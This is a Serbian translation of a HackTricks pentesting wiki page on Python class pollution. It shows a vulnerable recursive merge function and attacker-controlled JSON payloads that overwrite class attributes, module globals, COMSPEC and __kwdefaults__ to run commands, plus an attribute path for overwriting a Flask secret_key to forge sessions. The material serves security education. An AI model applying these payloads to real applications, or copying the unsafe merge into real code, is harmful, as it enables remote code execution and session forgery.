# <span class="translation-source-anchor" id="class-pollution-pythons-prototype-pollution"></span>Zagađenje klasa (zagađenje prototipa u Pythonu)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-example"></span>Osnovni primer

Promena `__qualname__` preko reference na klasu instance ažurira klasu i njene promenljive osnovne klase.<sup>[[1]](#references)</sup>

```python
class Company: pass
class Developer(Company): pass
class Entity(Developer): pass

c = Company()
d = Developer()
e = Entity()

print(c) #<__main__.Company object at 0x1043a72b0>
print(d) #<__main__.Developer object at 0x1041d2b80>
print(e) #<__main__.Entity object at 0x1041d2730>

e.__class__.__qualname__ = 'Polluted_Entity'

print(e) #<__main__.Polluted_Entity object at 0x1041d2730>

e.__class__.__base__.__qualname__ = 'Polluted_Developer'
e.__class__.__base__.__base__.__qualname__ = 'Polluted_Company'

print(d) #<__main__.Polluted_Developer object at 0x1041d2b80>
print(c) #<__main__.Polluted_Company object at 0x1043a72b0>
```

## <span class="translation-source-anchor" id="basic-vulnerability-example"></span>Osnovni primer ranjivosti

Rekurzivno spajanje može da prihvati ključeve mapiranja koje kontroliše napadač i da upiše ugnježdene vrednosti preko pristupa stavkama ili atributima.<sup>[[1]](#references)</sup>

```python
# Initial state
class Employee: pass
emp = Employee()
print(vars(emp)) #{}

# Vulenrable function
def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)


USER_INPUT = {
    "name":"Ahemd",
    "age": 23,
    "manager":{
        "name":"Sarah"
    }
}

merge(USER_INPUT, emp)
print(vars(emp)) #{'name': 'Ahemd', 'age': 23, 'manager': {'name': 'Sarah'}}
```

## <span class="translation-source-anchor" id="primeri-gadget-a"></span><span class="translation-source-anchor" id="gadget-examples"></span>Primeri gadžeta

<details>

<summary>Postavljanje podrazumevane vrednosti svojstva klase radi RCE-a (subprocess)</summary>

Zajednička osnovna klasa može da obezbedi podrazumevani atribut koji koristi gadžet za komande u klasi-sestri.<sup>[[1]](#references)</sup>

```python
from os import popen
class Employee: pass # Creating an empty class
class HR(Employee): pass # Class inherits from Employee class
class Recruiter(HR): pass # Class inherits from HR class

class SystemAdmin(Employee): # Class inherits from Employee class
    def execute_command(self):
        command = self.custom_command if hasattr(self, 'custom_command') else 'echo Hello there'
        return f'[!] Executing: "{command}", output: "{popen(command).read().strip()}"'

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

USER_INPUT = {
    "__class__":{
        "__base__":{
            "__base__":{
                "custom_command": "whoami"
            }
        }
    }
}

recruiter_emp = Recruiter()
system_admin_emp = SystemAdmin()

print(system_admin_emp.execute_command())
#> [!] Executing: "echo Hello there", output: "Hello there"

# Create default value for Employee.custom_command
merge(USER_INPUT, recruiter_emp)

print(system_admin_emp.execute_command())
#> [!] Executing: "whoami", output: "abdulrah33m"
```

</details>

<details>

<summary>Zagađivanje drugih klasa i globalnih promenljivih preko <code>globals</code></summary>

Mapa `__globals__` funkcije otkriva imenski prostor modula, dostupan preko metode definisane u tom modulu.<sup>[[1]](#references)[[4]](#references)</sup>

```python
def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class User:
    def __init__(self):
        pass

class NotAccessibleClass: pass

not_accessible_variable = 'Hello'

merge({'__class__':{'__init__':{'__globals__':{'not_accessible_variable':'Polluted variable','NotAccessibleClass':{'__qualname__':'PollutedClass'}}}}}, User())

print(not_accessible_variable) #> Polluted variable
print(NotAccessibleClass) #> <class '__main__.PollutedClass'>
```

</details>

<details>

<summary>Izvršavanje proizvoljnih potprocesa</summary>

Na Windowsu, `Popen(..., shell=True)` koristi promenljivu okruženja `COMSPEC` kao podrazumevanu komandnu ljusku, pa ovaj gadžet prikazuje preusmeravanje komandi preko promenljive okruženja.<sup>[[1]](#references)[[5]](#references)</sup>

```python
import subprocess, json

class Employee:
    def __init__(self):
        pass

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

# Overwrite env var "COMSPEC" to execute a calc
USER_INPUT = json.loads('{"__init__":{"__globals__":{"subprocess":{"os":{"environ":{"COMSPEC":"cmd /c calc"}}}}}}') # attacker-controlled value

merge(USER_INPUT, Employee())

subprocess.Popen('whoami', shell=True) # Calc.exe will pop up
```

</details>

<details>

<summary>Prepisivanje <strong><code>__kwdefaults__</code></strong></summary>

Python dokumentacija opisuje `__kwdefaults__` kao mapu podrazumevanih vrednosti za parametre koji se prosleđuju isključivo po imenu, a koji u definiciji funkcije slede iza `*` ili `*args`.<sup>[[4]](#references)</sup> Sledeći gadžet prepisuje tu mapu preko zagađene putanje funkcije.<sup>[[1]](#references)</sup>

```python
from os import system
import json

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class Employee:
    def __init__(self):
        pass

def execute(*, command='whoami'):
    print(f'Executing {command}')
    system(command)

print(execute.__kwdefaults__) #> {'command': 'whoami'}
execute() #> Executing whoami
#> user

emp_info = json.loads('{"__class__":{"__init__":{"__globals__":{"execute":{"__kwdefaults__":{"command":"echo Polluted"}}}}}}') # attacker-controlled value
merge(emp_info, Employee())

print(execute.__kwdefaults__) #> {'command': 'echo Polluted'}
execute() #> Executing echo Polluted
#> Polluted
```

</details>

<details>

<summary>Prepisivanje Flask tajne između datoteka</summary>

Ako klasa zagađenog objekta pripada modulu koji se razlikuje od modula ulazne tačke aplikacije, metode te klase u početku otkrivaju imenski prostor modula klase preko `__globals__`. Putanja kroz učitavač i `sys.modules.__main__` zatim može da dosegne modul ulazne tačke i njegov Flask objekat `app`.<sup>[[1]](#references)[[2]](#references)</sup>

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

Flask koristi `app.secret_key` za potpisivanje kolačića sesije; poznavanje ključa omogućava napadaču da kreira važeće podatke sesije.<sup>[[6]](#references)</sup>

Izvorni tekst prikazuje sledeću putanju za pristup vrednosti `app.secret_key`; CTFtime takođe sadrži kopiju teksta.<sup>[[2]](#references)[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

Promena ključa može da omogući potpisivanje zamenskih kolačića sesije i potencijalno eskalaciju privilegija; pogledajte [stranicu o alatima za Flask sesije](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).<sup>[[6]](#references)</sup>

</details>

Pogledajte i sledeću stranicu za dodatne gadžete samo za čitanje:


{{#ref}}
python-internal-read-gadgets.md
{{#endref}}

## <span class="translation-source-anchor" id="литература"></span><span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Zagađenje prototipa u Pythonu](https://blog.abdulrah33m.com/prototype-pollution-in-python/)
- [2] [Tekst rešenja zadatka task manager sa idekCTF-a 2022 (izvorni)](https://kdxcxs.github.io/posts/wp/idekctf-2022-task-manager-wp/)
- [3] [CTFtime – idekCTF 2022: tekst rešenja zadatka task manager](https://ctftime.org/writeup/36082)
- [4] [inspect — Pregled živih objekata](https://docs.python.org/3/library/inspect.html)
- [5] [subprocess — Upravljanje potprocesima](https://docs.python.org/3/library/subprocess.html)
- [6] [Brzi početak — Flask dokumentacija](https://flask.palletsprojects.com/en/stable/quickstart/)

{{#include ../../banners/hacktricks-training.md}}
